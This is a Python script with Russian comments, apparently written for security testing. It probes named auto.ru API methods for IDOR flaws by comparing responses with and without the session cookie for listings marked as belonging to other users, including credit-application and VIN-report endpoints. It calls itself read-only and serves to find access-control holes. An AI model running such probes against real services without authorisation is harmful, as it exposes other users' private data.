#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""idor_scan.py — быстрый прогон IDOR по списку методов.

Для каждого (метод, параметр) делаем ДВА запроса одним и тем же cookie-набором ACC1:
   A) как есть (авторизован)
   B) вырезав autoru_sid (неавторизован, но проходит антибот)
Классификация:
   A SUCCESS + B SUCCESS  -> публичные данные, НЕ уязвимость
   A SUCCESS + B НЕ SUCCESS -> авторизованный видит больше: смотреть, чужой ли объект
   A НЕ SUCCESS           -> endpoint закрыт/объект не найден

Чтение только. Данные не выгружаем — фиксируем факт наличия полей.
"""
import json, os, sys

TOOLS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "_tools")
sys.path.insert(0, TOOLS)
from au_client import Client

FOREIGN = "1132178624-a18b7521"   # чужое объявление
FOREIGN_ID = "1132178624"
SALE = "1133908687-a365f68e"      # чужое (продавца из лога)

CASES = [
    # (метод, тело, что считаем успехом)
    ("desktop-lk/getOfferCallsStats/", {"sale_id": SALE, "category": "cars"}, ("stats", "counters", "calls")),
    ("desktop-search/getOfferCallsStats/", {"sale_id": SALE, "category": "cars"}, ("stats", "counters", "calls")),
    ("desktop/getCardMixedListing/", {"offerId": FOREIGN, "category": "cars"}, ("offer", "card", "sale")),
    ("desktop-search/getCardMixedListing/", {"offerId": FOREIGN, "category": "cars"}, ("offer", "card", "sale")),
    ("desktop-search/getRichVinReport/", {"offerID": FOREIGN, "isCardPage": True}, ("report", "vin", "data")),
    ("desktop-lk/getUserCreditApplications/", {"page": 1}, ("applications", "items", "credit")),
    ("desktop-compare/getComparableOffers/", {"offerId": FOREIGN}, ("offers", "items", "compare")),
]


def j(r):
    try:
        return r.json()
    except Exception:
        return None


def classify(r):
    """(is_json, status_field, has_payload, keys)"""
    d = j(r)
    if not isinstance(d, dict):
        return False, "HTML", False, []
    st = d.get("status") or d.get("error") or ""
    keys = sorted(d.keys())
    return True, st, True, keys


def has_data(keys, markers):
    return any(any(m in k.lower() for k in keys) for m in markers)


def main():
    c = Client("ACC1", verbose=False)
    me = j(c.post("desktop-lk/sessionWithUser/", {"geo_radius": 100, "geo_id": [47]}))
    if not me or not me.get("auth"):
        print("! сессия ACC1 мертва"); return
    print(f"ACC1 auth ok, id={me.get('id')}\n")

    full = dict(c.cookies)
    nosid = {k: v for k, v in full.items() if k != "autoru_sid"}

    print(f"{'метод':40} {'AUTH':28} {'БЕЗ SID':28} вердикт")
    print("-" * 128)

    findings = []
    for method, body, markers in CASES:
        ca = Client("ACC1", verbose=False)
        ra = ca.post(method, body)
        cb = Client("ACC1", verbose=False)
        rb = cb.post(method, body, cookie_override=nosid)

        ja, sta, pa, ka = classify(ra)
        jb, stb, pb, kb = classify(rb)
        da = ja and has_data(ka, markers) and "ERROR" not in str(sta)
        db = jb and has_data(kb, markers) and "ERROR" not in str(stb)

        sa = f"{ra.status_code}/{sta}" + (" [data]" if da else "")
        sb = f"{rb.status_code}/{stb}" + (" [data]" if db else "")

        if da and db:
            v = "публично"
        elif da and not db:
            v = "!! AUTH-only -> проверить чей объект"
            findings.append(method)
        elif not da and not db:
            v = "закрыто"
        else:
            v = "аномально"
        print(f"{method:40} {sa[:26]:28} {sb[:26]:28} {v}")

    print("\n" + "=" * 128)
    if findings:
        print("Кандидаты на IDOR (доступно только авторизованным):")
        for f in findings:
            print("  *", f)
        print("Следующий шаг: проверить под вторым аккаунтом (ACC2) — если он тоже видит,")
        print("значит проверки владельца нет.")
    else:
        print("Кандидатов нет: либо публично, либо закрыто сервером.")


if __name__ == "__main__":
    main()